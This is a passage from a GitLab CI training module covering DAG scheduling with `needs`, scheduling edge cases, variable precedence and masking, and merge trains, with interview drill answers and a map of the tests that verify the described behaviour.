- **Production practice and trade-off:** Attribute failures by intersecting the failing files with each queued merge request's diff before blaming or removing a car (the train ejects genuinely failing cars itself), and keep `compare_to` path filters narrow; the trade-off is attribution effort against misdirected debugging.

## Expert and Niche Boundary Cases

- **Stage order ignored once `needs` edges exist — Trigger:** a deploy-stage job declares `needs` only on an early build job while an unrelated slow test job sits in an intervening stage. **Observable signal:** the deploy job starts before the test stage finishes, at its build prerequisite completion time, while the pipeline graph still renders stage lanes that make the deploy look correctly sequenced. **Blast radius:** an untested promotion if the deploy job itself is the release gate, invisible to reviewers reading stage lanes. **Decision/containment rule:** treat the `needs` graph, not stage order, as the only scheduling truth, encode every real gate as an explicit edge, and lint deploy jobs whose `needs` omit the test gate they visually follow. Proof: non-executable — scheduler dispatch against stage barriers is GitLab server behaviour not exercised by the hermetic suites; see [§1.2](#12-the-asynchronous-directed-acyclic-graph-dag-model).
- **Manual-job variable override diverges from automated runs — Trigger:** an operator supplies a variable when running a `when: manual` job on a commit that also ran automatically. **Observable signal:** the same SHA resolves a different effective configuration on the manual job run. **Blast radius:** a fix validated through a manual job does not reproduce in the automated pipeline. **Decision/containment rule:** avoid manual job variable overrides for deploy-defining keys and record resolved non-secret variables in logs. Proof: [`../examples/ts/02-gitlab-ci-execution-model-and-dag.test.ts`](../examples/ts/02-gitlab-ci-execution-model-and-dag.test.ts) › `"Manual-run variable override diverges from automated run on the same SHA"` (the automated context resolves the same key to the project value at tier 5 while the manual context resolves it to the manual job variable at tier 2).
- **Empty `needs` on a late-stage job — Trigger:** a deploy-stage job sets `needs: []` to escape the stage barrier. **Observable signal:** the job enters `pending` at pipeline creation with an empty workspace. **Blast radius:** the job races or runs without the artifacts it assumes. **Decision/containment rule:** forbid empty `needs` except on genuinely source-independent jobs; name real producers elsewhere. Proof: non-executable — pending-at-creation scheduling timing is server-side and not asserted by the hermetic suites; [`../examples/ts/02-gitlab-ci-execution-model-and-dag.test.ts`](../examples/ts/02-gitlab-ci-execution-model-and-dag.test.ts) › `"needs: [] starts with no prerequisites and downloads no earlier-stage artifacts"` models zero downloaded artifacts and skipped earlier-stage jobs only; see [§1.2](#12-the-asynchronous-directed-acyclic-graph-dag-model).
- **`allow_failure` prerequisite consumed downstream — Trigger:** a job with `allow_failure: true` fails and a dependent job still runs. **Observable signal:** downstream jobs start after a red prerequisite in the graph. **Blast radius:** a believed gate becomes advisory and defective output flows onward. **Decision/containment rule:** reserve `allow_failure: true` for telemetry and quarantine jobs whose output nothing downstream consumes. Proof: non-executable — job state transitions are server-side and not exercised by the hermetic suites; see [§2.1](#21-state-transition-invariants).

## Continuity

- **Previous module:** [Module 01: CI/CD Fundamentals and DORA](01-cicd-fundamentals-and-dora.md) defines the trunk-based workflow and declarative pipeline compilation that this execution model refines.
- **Next module:** [Module 03: Pipeline Reuse, Components, and Child Pipelines](03-pipeline-reuse-components-and-child-pipelines.md) composes this DAG out of reusable components and generated child pipelines.
- **Study path:** [STUDY-PATH.md](../STUDY-PATH.md) shows where execution-model fluency sits in the route before composition and runners.
- **Cross-track ownership:** [security-identity · Module 03 §5: Enterprise Secrets Management Architecture](../../../architecture/security-identity/modules/03-passwords-and-secrets-at-rest.md#5-enterprise-secrets-management-architecture) owns enterprise secrets management; this track adds only GitLab protected, masked, and precedence behaviour for CI variables.

## Interview Drill

<details><summary>1. What is the fundamental latency difference between synchronous stages and an asynchronous DAG in GitLab CI?</summary>

In a synchronous stage model, every stage acts as a global barrier: all jobs in stage $s_i$ must terminate successfully before any job in stage $s_{i+1}$ can be scheduled. The duration of each stage is determined by its slowest job (the straggler), and total pipeline latency is the sum of these stage maxima ($\sum \max \tau(j)$). In an asynchronous DAG pipeline configured with `needs:`, job scheduling is governed by individual causal dependencies. A job in a downstream stage begins the instant its specific prerequisite jobs finish, bypassing the stage barrier. The total pipeline duration is reduced to the critical path length of the graph, eliminating idle runner time caused by unrelated slow jobs.
</details>

<details><summary>2. How does setting `needs: []` alter the execution order of a job in GitLab CI?</summary>

Setting `needs: []` (an empty array) signals to the pipeline compiler that the job has zero causal dependencies anywhere in the pipeline. It completely detaches the job from its assigned stage. The job transitions to the `pending` state immediately upon pipeline creation, running concurrently with jobs in the very first stage (`build`), even if the job itself is assigned to `deploy` or `cleanup`. Furthermore, `needs: []` prevents the job from downloading any artifacts from previous stages.
</details>

<details><summary>3. Explain the difference between GitLab CI Artifacts and Caches in terms of storage, consistency, and lifecycle.</summary>

Artifacts are designed for guaranteed, deterministic inter-job communication and permanent build output archival. They are uploaded to GitLab object storage, tracked in PostgreSQL, downloadable via the GitLab Web UI/API, and protected by strict consistency (if an artifact upload fails, the job fails). In contrast, Cache is an ephemeral optimization designed to speed up builds across runs (e.g., storing package directories like `node_modules`). Cache is stored in an S3/MinIO bucket on the runner, operates on best-effort consistency (a cache upload/download failure never halts a job), can be expired or evicted at any time, and is not accessible via the GitLab UI.
</details>

<details><summary>4. How does the 15-tier variable precedence hierarchy resolve conflicts between `.gitlab-ci.yml` variables and Project CI/CD settings variables?</summary>

Variables defined in the project settings (`Settings > CI/CD > Variables`, Tier 5 unscoped, or Tier 4 when an environment scope matches the job) have higher precedence than variables declared inside the `.gitlab-ci.yml` file (`variables:` in a job at Tier 11, root-level (global) `variables:` at Tier 13). If a variable `DATABASE_URL` is set to `postgres://prod` in project settings and defined as `postgres://dev` in `.gitlab-ci.yml`, the job receives `postgres://prod`. Manual job variables (Tier 2) and pipeline variables from the Run new pipeline page, schedules, pipelines API, triggers API, `ci.variable` push option, or an upstream pipeline (Tier 3) take precedence over project settings variables, and policy variables (Tier 1) apply only to jobs a policy adds, allowing operators to override configuration for custom runs. Job-level YAML variables do not override project, group, or instance settings variables.
</details>

<details><summary>5. What is a "Semantic Merge Conflict," and how do Merge Trains prevent it?</summary>

A semantic merge conflict occurs when two concurrent branches merge cleanly at the Git text level without syntax conflict markers, but the combination of their changes breaks code compilation or test invariants (e.g., one branch modifies a function's required parameters while another branch adds a call to that function using the old parameters). Traditional CI runs tests only on the feature branch in isolation. Merge Trains eliminate this by executing speculative integration pipelines: each Merge Request is queued in a train and tested against an ephemeral ref representing the target branch plus all preceding Merge Requests in the train ($C_0 \oplus \text{MR}_1 \oplus \text{MR}_2$). If tests fail, the offending MR is dropped from the train, preventing broken states from ever landing on `main`.
</details>

<details><summary>6. Why must `rules:changes` be used with extreme caution on branch pipelines compared to merge request pipelines?</summary>

In Merge Request pipelines (`CI_PIPELINE_SOURCE == "merge_request_event"`), GitLab automatically compares the MR source branch against the target branch tip (`refs/heads/main`). `rules:changes` inspects the entire cumulative diff of the feature. However, in a standard branch push pipeline (`CI_PIPELINE_SOURCE == "push"`), GitLab defaults to comparing the pushed commit against its immediate parent commit (`HEAD~1`). If a developer pushes a branch containing multiple commits, or if a branch is pushed for the first time without a parent reference, `rules:changes` may evaluate against only the latest single commit, leading to jobs being unexpectedly skipped. To fix this, engineers must explicitly define `compare_to: "refs/heads/main"`.
</details>

<details><summary>7. What are the constraints for masking a variable in GitLab CI, and how do you handle complex secrets like private keys?</summary>

To be masked in job console logs, a variable must: (1) be a single line with no spaces, (2) have a minimum length of 8 characters, and (3) not match the name of an existing predefined or custom CI/CD variable; when **Expand variable reference** is enabled, the value must contain only alphanumeric characters plus `_ : @ - + . ~ = /`, while disabling expansion allows any characters. Multi-line secrets (such as PEM RSA/Ed25519 private keys or complex JSON service account files) cannot be masked natively. To secure them, engineers must either: store them as **File-type Variables** (which GitLab injects as a temporary file path rather than an environment variable, preventing accidental shell echo), base64-encode the payload, or authenticate via keyless OpenID Connect (OIDC) tokens.
</details>

---

## 11. Proof Map and Verification

The pipeline-rule evaluation, dependency-graph, artifact/cache guardrails, and variable-precedence behavior covered in this module are verified by [`examples/ts/02-gitlab-ci-execution-model-and-dag.test.ts`](../examples/ts/02-gitlab-ci-execution-model-and-dag.test.ts):

- **Rule and Workflow Guardrails**: Tests assert mixing legacy `only`/`except` with `rules` throws a parser error, a branch push with an open merge request creates duplicate pipelines without `workflow:rules`, and `rules:changes` without `compare_to` evaluates true on scheduled and tag pipelines.
- **DAG Construction and Scheduling Topology**: Tests execute `buildPipelineDAG` for Kahn topological sorting and cycle detection; a property test confirms exact sequential ordering for acyclic chains; `needs: []` starts with no prerequisites and downloads no earlier-stage artifacts; needs targeting a pruned job fails unless optional.
- **Artifact and Cache Guardrails**: Tests assert explicit `needs` restricts downloaded artifacts to causal parents, unkeyed or global cache keys are flagged risky, and missing `artifacts:expire_in` is flagged unsafe.
- **Variable Precedence Engine**: Tests execute `resolveVariablePrecedence` across representative tiers of the 15-tier hierarchy (policy 1, manual job 2, pipeline 3, scoped project 4, project 5, root-level (global) YAML 13, deployment 14, predefined 15), assert non-overridable predefined variables stay at tier 15, and verify manual-job variables diverge from automated runs on the same SHA.

Not executed in this suite: asynchronous `SCHEDULE-DAG-JOBS` dispatch, server-side merge-train cascade simulation (covered in Module 05's suite), and artifact expiry or retention timing.
